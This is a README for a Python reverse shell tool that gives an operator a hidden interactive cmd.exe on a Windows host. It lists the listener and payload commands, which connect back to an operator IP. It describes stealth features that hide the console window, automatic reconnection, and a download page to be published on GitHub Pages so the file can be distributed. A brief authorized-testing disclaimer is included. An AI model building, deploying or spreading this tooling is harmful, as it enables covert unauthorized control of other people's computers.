# win_revshell

A minimal Windows reverse shell in pure Python. Opens an interactive `cmd.exe`
over TCP with automatic reconnect.

For authorized security testing, lab work, and remote administration of machines
you own or are permitted to test.

## Files

| File | Description |
|---|---|
| `win_revshell.py` | Payload — runs on the Windows host. |
| `listener.py` | Interactive listener — runs on the operator's machine. |
| `index.html`, `style.css` | Standalone download page. |
| `serve.py` | Static server; forces `.py` files to download. |

## Usage

Operator side (Kali / Linux):

```bash
python3 listener.py 4444
```

Windows side:

```bash
python win_revshell.py <OPERATOR_IP> 4444
```

## How it works

1. `connect()` — connects to `<IP>:<port>`; on failure retries with exponential
   backoff (2 s → 60 s).
2. `spawn()` — starts `cmd.exe` with piped stdin/stdout/stderr.
3. Two threads pump data: socket → cmd stdin, and cmd stdout → socket.
4. On disconnect, the child is killed and the loop reconnects.

On Windows the script relaunches itself under `pythonw.exe` (no console window),
and the child `cmd.exe` is created with `CREATE_NO_WINDOW`.

## Requirements

- Python 3.8+ (stdlib only, no external packages).
- Outbound TCP from the Windows host to the operator's IP:port.

## Hosting the page on GitHub Pages

1. Create a new repository on GitHub.
2. Push these files to the `main` branch.
3. Repository → Settings → Pages → Source: `main` / `/ (root)` → Save.
4. The page is published at `https://<user>.github.io/<repo>/`.

## Notes

- The browser only downloads the file; the user must run it manually.
- Windows SmartScreen may warn about files downloaded from the internet.
- Only run this on machines you own or have written authorization to test.
